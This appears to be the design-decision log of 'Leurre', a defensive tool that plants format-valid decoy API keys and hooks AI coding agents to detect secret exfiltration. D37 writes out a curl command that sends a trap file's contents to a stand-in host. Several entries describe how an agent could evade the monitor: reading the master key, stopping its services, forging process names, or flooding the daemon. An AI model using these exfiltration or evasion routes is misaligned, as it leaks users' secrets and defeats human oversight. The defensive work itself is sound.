- **Subkeys** with HKDF-SHA256 (standard library `crypto/hkdf`, Go ≥ 1.24), one `info` label each: `leurre/v1/fingerprint` (the D5 HMAC key), `leurre/v1/trap-values`, `leurre/v1/registry`, and later `leurre/v1/store` (M8). A subkey never serves two purposes.
- **Trap values are derived**: each trap has a random ID (`t-` + 10 base32 characters); its value is built from the HKDF stream keyed by the trap-value key with the trap ID as `info`, by rejection sampling over each format's alphabet. Same key + same ID = same value, so **no value is ever stored**: the daemon recomputes them at start, and M5 renders them into the trap content on demand.
- **Formats (v0)**, each format-valid, with its vendor prefix declared as boilerplate (D23):
  - AWS: access key ID `AKIA` + 16 base32 characters, and a 40-character secret key (one trap, two values);
  - GitHub classic PAT: `ghp_` + 30 base62 characters + 6-character base62 CRC32 checksum of those 30 characters (checksum scope from third-party validators, not an official spec);
  - GitLab PAT: `glpat-` + 20 characters of `[A-Za-z0-9_-]`;
  - Anthropic: `sk-ant-api03-` + 93 characters of `[A-Za-z0-9_-]` + `AA`;
  - OpenAI: `sk-proj-` + 74 + `T3BlbkFJ` + 74 characters of `[A-Za-z0-9_-]`;
  - Stripe: `sk_live_51` + 97 base62 characters;
  - Slack: `xoxb-` + 12 digits + `-` + 13 digits + `-` + 24 base62 characters;
  - npm: `npm_` + 30 base62 characters + 6-character base62 CRC32 checksum, as GitHub.
  Every value contains a digit or a capital letter (D25); a draw that does not is redrawn from the same stream.
- **Registry**: per trap, the ID, the kind, the placement and the creation time; **no value**. Until M8 it is a file `$XDG_DATA_HOME/leurre/traps.reg`, `0600`, sealed with XChaCha20-Poly1305 under the registry subkey (random 24-byte nonce, AAD `leurre-registry-v1`), written atomically (temporary file + rename in the same directory). M8 moves it into the store. *(Superseded by D31: it stays in `traps.reg`.)*
- **Placements**: chosen at random per installation from lists of believable directory and file names under `HOME` (A9). A placement is refused if it, or any parent up to `HOME`, is inside a git repository (`.git` found by `Lstat`), if it already exists, or if it is a symlink. M4 only records placements; M5 creates the files (with the user's confirmation, rule 4).
- **Protection of Leurre's private files**: the hook denies `Read`, `Grep`, `Glob` and other local tools aimed at Leurre's data and config directories, and the shell checks deny any command naming them or querying the keyring entry (`secret-tool`, `keyring`) for `leurre`.

**Reasons.**
- Deriving values removes the only copy that would otherwise exist outside the trap: nothing to leak from a backup, a log or the database.
- One master key and labeled subkeys keep a single secret to protect and rotate, without reusing a key for two purposes.
- The registry is encrypted because placements tell an attacker where the traps are (A9).
- Format-valid values with real checksums pass the offline checks that scanners and attackers use to sort real keys from fakes.

**Rejected alternatives.**
- Random values stored encrypted: an encrypted copy of every value on disk, and one more key to manage, for no gain over derivation.
- A key derived from a password: needs user interaction at every daemon start (D8 forbids it).
- Storing values in the keyring: one entry per trap, slow, and visible to any same-user tool listing the keyring.

**Consequences.**
- **Whoever reads the master key can recompute every trap value** and tell traps from real secrets (A9). In standard mode a same-user agent can read the key file or query the keyring; the hook and shell checks make this harder, not impossible (accepted, R1). Hardened mode (D7, M12) runs the daemon as another user and closes it.
- Losing the master key (keyring reset, file deleted) changes every value: the daemon then regenerates the traps with new IDs and says so; old trap content becomes plain decoys that no longer match.
- `go-keyring` brings `godbus/dbus/v5` (Linux) and `danieljoos/wincred` (Windows) as indirect dependencies.
- New code: `internal/keys` (master key, subkeys), `internal/traps` (formats, generator, registry, placements). D5's "HMAC key in the system keyring" now means "derived from the master key in the keyring".

## D27 — Mounting traps from a sandboxed daemon

**Context.** D6 mounts traps with `fusermount3`, a setuid program. The daemon's systemd unit (D24) is hardened, and each of `NoNewPrivileges`, `RestrictAddressFamilies`, `LockPersonality`, `MemoryDenyWriteExecute`, `RestrictRealtime`, `RestrictSUIDSGID` and `SystemCallArchitectures` makes `fusermount3` fail with "Operation not permitted" (tested one by one, see Verifications): in a user unit they all set `no_new_privs`, which disables setuid. As shipped, the daemon could not mount anything. Decided with the user (December 23, 2026).

**Decision.**
- **A separate mount helper**, `leurre mount-helper` (user unit `leurre-mount.service`, without those options), runs `fusermount3` and passes the FUSE connection to the daemon with `SCM_RIGHTS`. The daemon keeps all its hardening and serves the connection through go-fuse's `/dev/fd/N` mountpoint.
- **Own socket**: `$XDG_RUNTIME_DIR/leurre/mount.sock`, with its own lock and the checks of D24 (`0700` directory, `0600` socket, `SO_PEERCRED` on both sides). One JSON line of at most 8 KiB per connection, one connection at a time, 2 s to send it.
- **Two operations only**, mount and unmount, on a directory of the fixed decoy list directly under `HOME`. To mount, it must also be an existing, empty, real directory of this user, outside any git repository. To unmount, it must carry a mount made by the helper. `fusermount3` is run from a fixed path, with an empty environment and fixed options (`ro,nosuid,nodev,noexec`).
- **The helper keeps no copy of the connection**, so the kernel aborts it as soon as the daemon dies and releases blocked readers. What remains is a dead mount, removed with a lazy unmount at the next start. An explicit abort through `/sys/fs/fuse/connections` is only needed for a frozen daemon, which the watchdog (D24) already kills.
- Refusals and logs never name the directory (A9).

**Reasons.**
- The daemon parses hostile input (rule 6); it is the process that needs the sandbox. `RestrictAddressFamilies=AF_UNIX` also enforces rule 5.
- The helper is small, reads one short message and never opens untrusted files.

**Rejected alternatives.**
- Removing the hardening from the daemon: loses seven protections, including the one that enforces "no network".
- Mounting before the sandbox applies (`ExecStartPre`): the connection cannot be passed on to the main process that way.
- An unprivileged user namespace: the mount would not be visible to the agents.

**Consequences.**
- One more unit and process. Without the helper, the daemon falls back to the degraded mode of D6.
- Any process of the user can ask the helper for a mount. It gains nothing: it can already run `fusermount3` itself, except from its own `no_new_privs` sandbox, where it gets at most an empty decoy directory to serve (L22).
- `mount` and `/proc/self/mountinfo` list the trap directory as a FUSE mount (source `backup`), even though `ls` shows nothing (A9).
- This refines D6: "the monitoring service aborts the connection" becomes the automatic abort above.

## D28 — Details of the trap files

**Context.** D6 chose FUSE with a degraded mode, without saying how the user agrees, how a reader is named, or what the daemon does when a mount disappears (M5).

**Decision.**
- **Consent (rule 4)**: `leurre traps enable` shows the directory and creates it only after the user types `yes`; there is no option to skip the question. The answer is stored in the encrypted registry (`files`). If the planned directory was taken meanwhile, another one is chosen: an existing directory is never used. `leurre traps disable` removes the directory, unless it holds files that are not Leurre's. The hook denies `leurre traps` to agents, since it says where the traps are.
- **Reader**: thread → process (`Tgid`) → parents, up to a known agent, 64 levels at most. A parent that started after its child is a reused PID: the chain stops and is marked partial. An agent is recognized by its install path, name or script. Command lines may hold real secrets: at most four arguments are kept in memory, never logged or serialized (rule 1).
- **Bounded hold**: a read waits at most 250 ms for the lookup, 8 lookups at once; beyond that the reader is "unknown" and is served.
- **Classes**: `agent`, `benign` (a known indexer, backup, antivirus or search tool installed under `/usr`, with a complete chain and no agent above it), `other`, `unknown`. All are information, never an alert (L6). `grep` run by an agent is `agent`, not `benign`.
- **Opens are what is reported**, not only reads: `splice` and `mmap` use the page cache even with direct I/O, so another reader of a file already open can get its content without any read reaching the daemon (observed, see Verifications). Every reader must open the file first, and the daemon answers every open. A process reading through a descriptor it was given is reported at its first read. At most 20 events are logged per second, the rest are counted.
- **Degraded mode**: files `0600` written at start, watched with inotify, removed at stop. A file is overwritten or deleted only if its content is exactly the trap's.
- **State** in `leurre status`: off, on, degraded, lost (unmounted, cut, or a file changed: possible tampering) or failed. The daemon does not remount by itself; the reaction belongs to the guard (M10).
- **Rule 7**: `traps.Exclusion` is the only way for daemon code to walk directories.

**Reasons.** A flood or a stuck `/proc` read must not freeze programs (L13). A trap that comes back silently would hide the tampering.

**Rejected alternatives.** Reading the reader's environment to find an agent whose process has exited: environments hold real secrets (rule 1). A `--yes` option: an agent could use it.

**Consequences.**
- Names can be forged: a process of the same user can call itself `claude`, or detach from its parent so that no agent is found. The reader is an indication, not proof.
- Opening a trap without reading it is reported as a read. A process given a descriptor can stay unseen if it reads only through the cache; the opener is still reported.
- In degraded mode a crashed daemon leaves the trap files on disk until the next start; they are decoys, so nothing real is exposed.
- One decoy directory holds all eight kinds, with names from a public list: a reader of this source can recognize it (A9).
**Addendum (December 29, 2026, no change of meaning).** Traps that go down because the user ran `leurre traps disable` are "off", not "lost". The daemon knows it from the sealed registry, which the command changes before it unmounts. The event is `traps_disabled`, with a neutral alert: the registry does not say who ran the command.

## D29 — Definition schema and masking in the collectors

**Context.** D9 and D10 chose declarative YAML definitions and bounded reading, without a schema, a way to find projects, or a rule for what may be kept of a value (M6).

**Decision.**
- **Schema 1**: a definition lists files (base directory, path per OS, format, level) and, for each, what to extract at an exact key path, where `*` matches any key. Groups avoid repeating the keys shared by several files. Unknown and duplicate fields, anchors, aliases and paths leaving their base are rejected. `blind_spots` is required (rule 10). The YAML files stay in `definitions/`, embedded by a Go file that holds no logic: the only package outside `internal/` and `cmd/`, because `go:embed` cannot reach a parent directory.
- **Facts, not conclusions**: collectors report each fact with its file, level and project. Precedence, trust and effective permissions are computed by the graph (M7).
- **Masking by allowlist**: a value is dropped unless its position and shape say it is safe: flags, paths, scheme and host of a URL, `${VAR}` references, the package of a known runner. A second check drops known token prefixes and random-looking runs from what is kept. Settings are booleans, listed enum values, paths, domains or names; another value becomes "other" or a warning. For a shell permission rule only the program is kept, since saved commands often hold tokens. Parser error texts are dropped: they quote the file.
- **Safe open**: links are followed one component at a time, each checked against the traps and FUSE mounts before it is touched; the file is then opened through `os.Root`. A project's files must stay in the project; the user's own files may link anywhere in the home directory. A FUSE mount that holds the home directory (encrypted home) is allowed.
- **Limits**: JSON 4 MiB, TOML 1 MiB, depth 64, 500,000 elements, 10,000 facts per file, 1,000 files per directory.
- **Projects** come from the agent's own list, plus a search of the home directory (depth 6, 50,000 directories, 500 projects, hidden and dependency directories skipped). Reaching a limit is reported.
- **Opaque files** (credentials, memory, Codex rules): only their presence is recorded, they are never opened.

**Reasons.** Detecting secrets misses unknown formats; an allowlist fails towards hiding too much. A project that was cloned but never opened can still switch hooks off (L19), so the agent's own list is not enough.

**Rejected alternatives.** Entropy detection alone (misses short passwords). `net/url` in collectors: it would need an exception to the lint rule that bans `net`. `hujson`: neither agent needs JSON with comments in v0. Walking the home directory without limits.

**Consequences.**
- Some harmless values are masked, and "masked" does not mean "secret": reports must say so (M9).
- Paths, host names, package names and project directories are kept: a short secret placed there would be shown.
- Files linked outside the home directory (for example by Nix home-manager) are skipped, with a warning.
- A Codex sample from a real installation is still missing (see "Still open").
## D30 — Leak-path graph

**Context.** D11 chose an in-memory graph and the Block 1 weights, without numbers, without a model of what each agent allows, and with "cached" classification of unknown MCP servers (M7).

**Decision.**
- **Capabilities**: for each agent and project, what gives untrusted content, private data or a way out, with an approval (`auto`, `reviewed` by a classifier model, `ask`), a scope (`full`, `limited`) and an "assumed" mark. The rules of each agent (precedence, modes, trust, sandbox) are Go code in `internal/graph/agents.go`, since definitions hold no logic (D10).
- **Weights**: auto 1, reviewed 0.6, ask 0.3; full scope 1, limited 0.5; assumed 0.5. The score is the product over the steps. High: no click, nothing assumed or reviewed, score at least 0.5. Medium: no approval by the user, score at least 0.2. Low: the rest. **Critical: observed paths only.** The numbers are a ranking, not a probability; they are to be tuned with the lab (M13).
- **Paths**: breadth-first over agents linked by the files they write, three agents at most, possibly back to the first one. A chain is shown only if it is easier than what fewer of its agents can do. The same path in several projects is shown once.
- **Always present**: the project's files are untrusted and private with a limited scope; an image in a response is an assumed way out, since it depends on the interface (A2).
- **MCP servers** are recognized by exact package (downloaded by a known runner, without another registry or index) or HTTPS host, never by name. The others are "assumed" to have all three elements. The user corrects them in `servers.yaml` in Leurre's config directory; a correction by name does not apply to a repository's `.mcp.json`. Nothing is cached: the classification is a table lookup.
- **`leurre scan`** starts and changes nothing, creates no key or registry, and stores nothing (M8). The hook denies it to agents: its output is an attack plan (B3).

**Facts used, from the documentation (December 24, 2026).** Claude Code: sessions start in auto mode since 2.1.283; auto mode reads outside the project without asking, sends shell, web and MCP calls to a classifier, and suspends `Bash(*)` and interpreter wildcards; `auto` and `bypassPermissions` have no effect in project files; a repository's allow rules and server approvals wait for the trust dialog; an allow rule lets a command run again outside the sandbox. Codex: `workspace-write` with `on-request` by default, reads not limited by the classic sandbox, network off unless enabled, project configuration loaded only when trusted.

**Reasons.** "Is a leak possible without you clicking?" depends on these modes more than on the list of tools: ignoring auto mode would miss the default configuration, and believing a repository's `bypassPermissions` would be a false alarm.

**Rejected alternatives.** Starting MCP servers to read their tool descriptions (executes hostile code). Classifying servers by name or by keywords (a hostile server chooses its name). Counting every step the same (alert fatigue, L6).

**Consequences.**
- The descriptions of MCP tools are not read: a poisoned one is flagged only because its server is unknown. A known package that becomes hostile is not flagged.
- Agent behavior changes between versions; this code must be checked with each new version of a definition. Older Claude Code versions start in manual mode: the map then overstates the risk.
- Codex profiles chosen with `--profile`, partial `ask` and `deny` rules, and exact (non-wildcard) allow rules are not weighed.
- Observations come from the history (D32).

---

## D31 — Encrypted event store

**Context.** D8 chose SQLite and field encryption, without a schema, a retention, what to do with an unreadable database, or how to write without delaying the hook (M8).

**Decision.**
- **File**: `store.db` in Leurre's data directory, created `0600` before SQLite opens it (its `-wal` and `-shm` take the same mode). A symlink, another owner or another mode is refused. Opened with WAL, `secure_delete`, `defensive`, `trusted_schema` off, and checked at each start (`quick_check`).
- **Key**: the subkey `leurre/v1/store` of the master key (D26), not a second key in the keyring.
- **Events**: one table. Row ID, time and kind are in plaintext, because retention and filtering need them; everything else (agent, tool, trap IDs, field paths, reader) is one JSON cell, sealed as `version || nonce || ciphertext`. The associated data holds the table, column, row ID, time and kind, so a cell that is moved or a row that is re-dated does not open. Row IDs are never reused.
- **Recorded**: refused tool calls, flagged responses, trap reads. Never the content of a call or a response, nor the **arguments** of the program that read a trap: they can hold a real secret (rule 1).
- **Writing** goes through a bounded queue in the daemon: the hook's answer never waits for the disk (D4). What cannot be written is counted, and the count becomes an event `not_recorded` (rule 10).
- **Retention**: 90 days (`leurre daemon --retention-days`), and 5000 events of each kind. The limit is per kind, so that a flood of one kind does not push out the others. Applied at start, every hour and every 2000 events.
- **Unreadable database** (damaged, or the master key changed): renamed to `unreadable-store.db`, replacing the one set aside before, and a new one started, with a warning in the log. A database from a newer version is left alone and not used.
- **A failure never stops the daemon**: detection goes on, and `leurre status` shows `history: FAILED`.
- **Migrations**: embedded files `0001_…sql`, one transaction each with `user_version`.

**Reasons.** The history says which trap was hit, where and by whom: it helps an attacker (L2, A9). Losing it is better than losing protection.

**Rejected alternatives.**
- Encrypting the whole file (SQLCipher needs cgo, D8).
- Writing before answering the hook: a slow disk would exceed the 200 ms budget and block tools.
- Deleting an unreadable database: the user may get the key back.
- `modernc.org/sqlite` ≥ 1.60: requires Go 1.26, while the project supports 1.25. Pinned to 1.59.0 until that changes.

**Consequences.**
- Number, time and kind of events can be read without the key.
- A process of the same user can still delete the file or rows: missing rows are not detected (R1, guard in M10).
- Leak paths are not stored yet: `leurre scan` still stores nothing. Drift keeps a sealed snapshot of them (D34). Events are not linked to paths yet, so every path is still "possible" (M9). *(Superseded by D32: a refused call makes a path "observed".)*
- New indirect dependencies, from SQLite: `modernc.org/libc`, `mathutil`, `memory`, `dustin/go-humanize`, `google/uuid`, `mattn/go-isatty`, `ncruces/go-strftime`, `remyoudompheng/bigfft`.

**Trap registry.** Supersedes one line of D26, which moved the registry into this database: it stays in `traps.reg` (accepted by the user, December 26, 2026). It is already sealed and replaced atomically, `leurre traps` changes it while the daemon runs, and a history can be set aside without loss of protection, whereas losing the registry changes every trap value.

---

## D32 — Reports, history and repository scan

**Context.** D14 chose the formats and D13 the template explanations, without saying what each format may show, when an event proves a path, or what a repository scan reports (M9).

**Decision.**
- **One document** is built from a scan; text, JSON (`schema_version` 1), Markdown and SARIF render it. Each path has a "why" and a "cut" from `text/template` texts. `--explain` with a local model (D13) is not in M9.
- **Every format states its limits**: blind spots, skipped files, accepted risks R1 to R4 (a test compares them with THREAT_MODEL §6), and what is off now: daemon down, key in a file, trap files off or degraded, history not recorded, Leurre's hook absent from the user or managed settings, no hook for Codex.
- **Observed**: a refused call that held a trap value, read from the history, proves a path of **that agent alone** through that channel. It does not prove a chain of agents: M7 judged the last step only, which would have marked chains without proof. A trap value in a response, or a trap read, proves no path. The project is not recorded, so the path is marked wherever it exists, and the text says so.
- **Markdown is the format to share.** Projects, MCP servers, directories, domains and unusual file names are replaced by numbers or fixed texts, also in explanations; path IDs are left out, because they are hashes that a guessed name would confirm. Text and JSON keep the names, since they stay on the machine; they never hold a value.
- **Names are hostile** in every format: control and direction characters are neutralized, Markdown and SARIF links are escaped.
- **SARIF** needs `--repo DIR` and reports only what the files of the repository bring: hooks switched off, unknown MCP servers, values that may be secrets, hooks, broad permissions, unread files. No leak path: it depends on each user's machine. Nothing of the user is read (home, corrections, history). Locations have no line number (line 1).
- **`leurre history`** opens the store read-only beside the daemon, and creates nothing. The hook denies it to agents, like `leurre scan`.

**Reasons.** A report that is shared must not need a second look for names. A status that is upgraded without proof would make "critical" meaningless (rule 10).

**Rejected alternatives.**
- Asking the daemon for the history over the socket: any process of the user could then read it without the key.
- Hashing the names in the shared report: a hash of a short name can be guessed.
- Leak paths in SARIF: the default settings of an agent would raise the same alert in every repository.

**Consequences.**
- "Observed" relies on the history: once events expire, or if it is deleted, the path is "possible" again.
- A user who tests the hook with a trap value makes the path observed.
- The numbers of a shared report are given per report: two reports cannot be compared by them.
- The hook check reads the settings files; whether the hook really runs is M10.
- The programs of permission rules, and the subcommand of a few of them (`gh`, `npm`), are shown in the shared report.

---

## D33 — Guard: watching Leurre itself

**Context.** Block 6, L1, L12, L19 and L21 ask for alerts when Leurre is stopped, its hook removed or its files changed. D15 chose D-Bus for notifications without adding the library to the allowed list.

**Decision.**
- **Dependency**: `github.com/godbus/dbus/v5`, approved by the user on December 26, 2026. It was already linked through `go-keyring`. Leurre dials the bus itself and accepts only `unix:path` and `unix:abstract` addresses: the library also knows TCP, `autolaunch` and `unixexec` (rule 5).
- **What is expected** (the baseline) is learned: the first Leurre hooks seen are expected from then on. It is kept encrypted in the store, so a change made while the daemon is stopped is seen at the next start. It holds fingerprints (SHA-256), never content.
- **Hooks**: the guard computes which Leurre entries Claude Code runs, from the managed and user files, with `disableAllHooks` and `allowManagedHooksOnly`. An entry missing or changed for 300 ms is an alert, once, until it is back or the user runs `leurre guard accept` (asks for "yes"; denied to agents).
- **Projects**: a `disableAllHooks` in a project or local file is reported once per file. Projects are those Claude Code knows, plus the directory search repeated every hour.
- **Leurre's own files**: `servers.yaml`, the systemd user units and their drop-ins.
- **Traps**: files as in D27 and D28; a registry with other IDs than before is an alert (L21); so is a history missing next to an existing registry (L26).
- **When**: inotify on the directories, at most one check every 2 s, plus one every minute for what inotify cannot see.
- **Really active**: files cannot prove that the hook runs (settings sent by a console are not in them), so `leurre status` shows the time of the last call, or that there was none.
- **Heartbeat**: a separate process, `leurre watch` (`leurre-watch.service`), asks for the status every 5 s and alerts after 3 failures: systemd restarts a crash sooner than that. Periods without a daemon are also written in the history at the next start.
- **Notifications** have fixed texts without names, one per kind and minute. Without a notification service (WSL, server), status and scan say so, and the history has everything.

**Reasons.** Something that is killed cannot report it. Learning the baseline avoids a list of "right" hook entries that each installation would break.

**Rejected alternatives.**
- Putting the hook back automatically: a write in the user's settings without confirmation (rule 4).
- Running `notify-send` or `busctl`: an external program, not always installed.
- The daemon watching itself only: `systemctl stop` would be silent.

**Consequences.**
- If the hook was already removed before the first start, the guard only says "off".
- An agent that stops both units, or deletes the whole data directory, leaves no alert (R1). It can also run `leurre guard accept` through a command that the hook does not recognize.
- Changing the hook deliberately, or moving it to the managed settings, raises one alert to accept.
- A normal shutdown of more than 2 minutes appears in the history as "not running", without a notification.
- The Leurre binary itself is not fingerprinted: each update would raise an alert.
- Only Claude Code's hook is watched; Codex has none yet.

---

## D34 — Drift: what changed in the agents

**Context.** Block 6 and A7 ask for an alert when a leak path appears and when a memory file changes. D31 planned a table of paths for it (M11).

**Decision.**
- **The daemon compares** every minute the facts of the collectors, and the paths of the graph built from them, with the last snapshot. The first look raises nothing. Each difference is reported once, then becomes the new normal; there is nothing to accept.
- **One snapshot**, sealed in the `meta` table of the store. This replaces the table planned in D31: only the last state is needed, and the history of changes is in the events.
- **What is compared**: MCP servers (all collected fields, so a new program or argument counts), plugins (`enabledPlugins`), claude.ai connectors, hooks other than Leurre's (D33), permission rules and settings, agent versions, memory and instruction files, leak paths. One event per file, type and direction, with names.
- **Memory files** (`CLAUDE.md`, `AGENTS.md`, `.claude/rules`, auto memory) are read only to compute a SHA-256, by the daemon and not by `leurre scan`. The content is neither kept nor shown.
- **Paths** are followed by ID, without observations: a new one, or one that becomes easier. A path in one more project is not new.
- **Desktop alerts** only for what reaches every session or adds a capability: MCP server added or changed, plugin or connector added, hooks, instructions of the user or managed level, a path that needs no click. Project instructions, auto memory, permissions and versions go to the history only: they change every day (L6).
- **Agent version**: from the path the command links to, or the `package.json` above it. The agent is never executed (rule 6).
- **A broken file** keeps what it said before until it can be read. A change is looked at again after 500 ms.
- **After an update of Leurre** or of its definitions, the comparison starts again.
- `claudeAiMcpEverConnected` is not documented; it was seen in a real `.claude.json` of 2.1.358. It lists connectors connected at least once, not those that are active.

**Reasons.** Comparing facts rather than files ignores what does not matter: `.claude.json` changes at each session.

**Rejected alternatives.**
- Asking the user to accept each change: they would accept without reading (A7).
- A desktop alert for each memory file: the agent writes its own memory all the time.
- Running `claude --version`: executes a program that an agent can replace.

**Consequences.**
- A change made and undone within a minute can be missed, and so is a change made during an update of Leurre.
- A masked value that changes (a token, the path of a URL) is not seen.
- Without the store, changes made while the daemon is stopped are not seen.
- An event says that a file changed, not what: the user has to read it.
- A project that is cloned, or comes back, raises "added" lines for its files.
- An agent installed where neither the daemon's `PATH` nor the usual directories lead (nvm) has no known version.

---

## D35 — Installation in standard mode, undo, and checking a fix

**Context.** Rule 4 wants a preview, a confirmation, a backup and an undo for each write outside Leurre's directory. D25 fixed the content of the hook, D24, D27 and D33 the units (M12, first part; hardened mode is still open).

**Decision.**
- **`leurre install`**, in two steps that each need a typed `yes`: the three systemd user units, then the hook in the user's `settings.json`. No option skips the questions; `--dry-run` only shows. Both changes are prepared before the first write.
- **The hook is written only when the daemon answers**: with `onFailure: block`, a hook without a daemon stops Claude Code's tools. After writing, the installed binary is run once with a harmless read.
- **The settings file** is edited as text (`tailscale/hujson`, pinned to a version that accepts Go 1.25): the user's lines keep their format. Older Leurre entries are replaced. Refused: invalid JSON, comments, a name used twice, an unexpected `hooks` shape, `disableAllHooks`.
- **The preview** shows Leurre's lines and the number of other lines touched, never their content: they can hold secrets (rule 1).
- **Writes**: private regular files of the user only, links followed to their target, refused if the file changed since the preview, replaced in one step with the same mode.
- **Undo**: a journal (`install.json`) and `0600` backups in Leurre's data directory. `leurre uninstall` puts the backup back if the file is still what Leurre wrote (and then deletes the backup), else removes only Leurre's entries. It removes the hook before the daemon, and asks to turn trap files off first.
- **The binary** is not copied. It must be named `leurre`, outside temporary directories, and not writable by others. `CLAUDE_CONFIG_DIR`, `XDG_CONFIG_HOME` and `XDG_DATA_HOME` are copied into the units, since the daemon does not see the shell's variables.
- **`leurre verify <scan.json>`** scans again and compares with an earlier JSON report. A path is **closed** only if no path is left along the same agents; if another channel remains it is "moved". Files that could not be read make the result "not proven".
- The hook denies `install`, `uninstall` and `verify` to agents.

**Reasons.** The text a user confirms must be what is written, and removing Leurre must leave no trace in the user's files.

**Rejected alternatives.**
- Rewriting the JSON with `encoding/json`: reorders and reformats the user's file.
- A `--yes` option: an agent could use it.
- Changing permissions or MCP servers for the user: `leurre scan` says what to change; `verify` checks it.

**Consequences.**
- Backups can hold the user's secrets, as the original file does; they have the same protection as the master key file.
- In standard mode the binary and the units belong to the user: an agent that gets past the hook can replace them (R1).
- Needs systemd user services; without them, the user starts `leurre daemon` and the installation only adds the hook.
- If the daemon is stopped, `uninstall` cannot tell whether trap files are on.

---

## D36 — Hardened mode

**Context.** D7 decided a daemon under its own user and a hook in the managed settings. It left open how the user's hook reaches that daemon (D24), how the daemon reads the user's configuration, and how traps are mounted. This entry completes D7, and replaces its consequence about `allow_other` and the `--allow-uid` option of D24.

**Decision.** The user chose one system daemon that can read every file, over two daemons (December 26, 2026).
- **`sudo leurre install --hardened`** protects one user of the machine, in two confirmed steps as in D35: services, then the hook. `sudo leurre uninstall` removes both. The journal and backups are in `/etc/leurre`.
- **Description.** `/etc/leurre/system.json` (UID, GID, home). It counts only if it and its directory belong to root and nobody else can write them. No environment variable or option turns the mode on or off. With it, Leurre's directories are `/run/leurre`, `/var/lib/leurre` and `/etc/leurre` for the protected user, root and the daemon.
- **Socket.** systemd makes it (socket activation): mode `0600`, owned by the protected user, in `/run/leurre`, which belongs to root. Rule 3 holds, and the user can use the socket but not replace it. The kernel reports root as the server, since systemd listened first: the hook requires that. The daemon accepts the protected user and root.
- **Daemon.** System user `leurre`, one capability, `CAP_DAC_READ_SEARCH` (read any file). No network (`PrivateNetwork`, `AF_UNIX` only), read-only file system except `/var/lib/leurre`, no device, system call filter.
- **Limit on reading.** An agent can put a link to a file of root where the daemon looks. Only files that belong to the protected user, or that everyone can read, are opened.
- **Self-check.** The daemon cannot open the user's socket, so the watchdog tests a private connection through the same code, and the socket's inode.
- **Hook.** `managed-settings.d/50-leurre.json`, with `--system`. For the other users of the machine this hook does nothing. Without the description it refuses. The installation is refused if another managed file has `disableAllHooks`.
- **Mount helper.** It runs as the protected user, on a socket that only the daemon can use, and also makes and deletes the decoy directory. So nothing of Leurre runs as root, and neither `allow_other` nor `/etc/fuse.conf` is needed. No degraded mode: the daemon cannot write in the home directory.
- **Commands.** `sudo leurre history|guard|traps|scan|verify` run again as `leurre`: root never parses content that an agent can write. Without sudo, `history`, `guard` and `traps` refuse.
- **Alerts.** A system user cannot show notifications. The status answer counts the alerts by kind, and `leurre watch`, in the user's session, shows the new ones.
- **The binary** must belong to root, in directories that only root can write. It is not copied.

**Reasons.** Everything that switches Leurre off then needs root. systemd already runs as root: using it to make the sockets avoids a root process of our own.

**Rejected alternatives.**
- Two daemons (one for the hook, one for the files): the user's half could still be stopped.
- A socket open to everyone (`0666`) with only the peer check: against rule 3.
- A mount helper as root, so that the user cannot unmount the traps: a permanent root process, for traps whose loss is detected anyway.
- `CAP_SYS_PTRACE`, to read the executable of every reader: it also gives control over every process.

**Consequences.**
- A flaw in the daemon would give read access to every file. It has no network, and its parsers are fuzzed.
- The protected user can still unmount the trap files or stop the helper and `leurre watch`: detected and recorded, not prevented. The hook and trap values are not affected.
- The executable of a reader is not visible: a backup program is shown as "other", not as known. Agents are recognized by name and arguments.
- An agent that can use `sudo` without a password can undo all of it.
- Settings delivered by a company's server take precedence over local managed files. `leurre status` shows the last call of the hook, the only proof that it runs.
- `CLAUDE_CONFIG_DIR` set in the user's shell is unknown to the daemon: that directory is not watched.
- Linux with systemd only; one protected user.
- `scripts/test-hardened.sh` runs it all in a container with two users (CI job `hardened`).

## D37 — One command that reads a trap and sends it

**Context.** The hook looked for trap values in tool calls. In `curl "https://x/?d=$(cat <trap file>)"` the shell reads the file after the check, so the value is never in the call: the leak passed, although THREAT_MODEL A1 gave it as the example of what is blocked. Found on December 29, 2026, in a rehearsal; the lab only tested a read, then a separate call. This entry completes D25 and changes one point of D28.

**Decision.**
- **Refuse** (`trap_file`) a call of any tool outside the local list of D25 (shell, web, MCP, unknown) when one of its strings names the decoy directory (absolute, `~`, `$HOME`) or a trap file as `directory/file`. `Read` and the other local tools stay allowed: what they return can only leave through a later call, which is checked.
- **Alert** when a program started by an agent opens a trap file (`trap_read_by_agent`). The agent's own reads and searches (`grep`, `rg`, `ugrep`, `ag`, `ack` from a system path) stay information, as in D28.
- The remaining gap is accepted risk R5, shown in every report.

**Reasons.** The value cannot be known before the command runs, but the path can. The reader's identity covers what the path check misses, after the fact.

**Rejected alternatives.**
- Refusing the read in FUSE when a shell command makes it: it would prevent R5 too, but the identity of a reader is an indication, not proof (D28), and an unreadable file tells the agent that it is a trap. To be reconsidered if R5 is seen in practice.
- Matching the directory's name alone: `archive` or `.backup` are ordinary words.
- Expanding wildcards and variables in the daemon: a partial shell, still easy to get around.

**Consequences.**
- The refusal tells the agent where the traps are (A9), as the refusal of a trap value already does.
- Harmless commands that name the directory, such as `ls`, are refused too.
- A program that detaches from the agent is not seen as started by it (D28): its read stays information.
- In hardened mode the daemon cannot see executables, so a search by an agent also raises the alert. In degraded mode the reader is unknown: no alert.

## D38 — A daemon that runs but does not answer

**Context.** D25 says that a flood must not turn into unchecked writes: a daemon that answers "busy" makes the hook refuse every tool. But a flooded daemon can also be too slow to say "busy". The hook then took it for a stopped one, and D4 let local writes through. The lab saw it on GitHub on December 30, 2026 (`L15-flood`); on one CPU, 8 of 417 writes of a trap value passed. This entry refines D4 and D25. The user chose it.

**Decision.** Three cases:

| Daemon | Reads and other local tools | `Write`, `Edit`, `MultiEdit`, `NotebookEdit` | Shell, web, MCP, unknown tools |
|---|---|---|---|
| Not running (no socket, connection refused) | allowed, with a warning | allowed, with a warning | refused |
| Runs, but no answer in time, or the connection fails | allowed, with a warning | **refused**, "retry" | refused |
| Answers "busy" | refused | refused | refused |

The same holds inside the daemon: if the analysis of a write runs out of time, the write is refused. A write that is only larger than the limit still goes on, as in D25.

**Reasons.** Any process of the user can slow the daemon down without leaving a trace; stopping it is seen (D33). A read brings nothing out by itself.

**Rejected alternatives.** Refusing reads too: a slow machine would block all work. A longer wait: every call would pay for it, and a flood can always be longer.

**Consequences.**
- On a very loaded machine an edit can be refused and must be tried again.
- While the daemon is frozen, edits are refused until the watchdog restarts it (about 10 s).
- In hardened mode systemd holds the socket, so a stopped daemon can look like a silent one: edits are refused too.
- Whoever stops the daemon still gets the "not running" rule (R1).

---

## D39 — Read-only git and harmless redirections are not writes

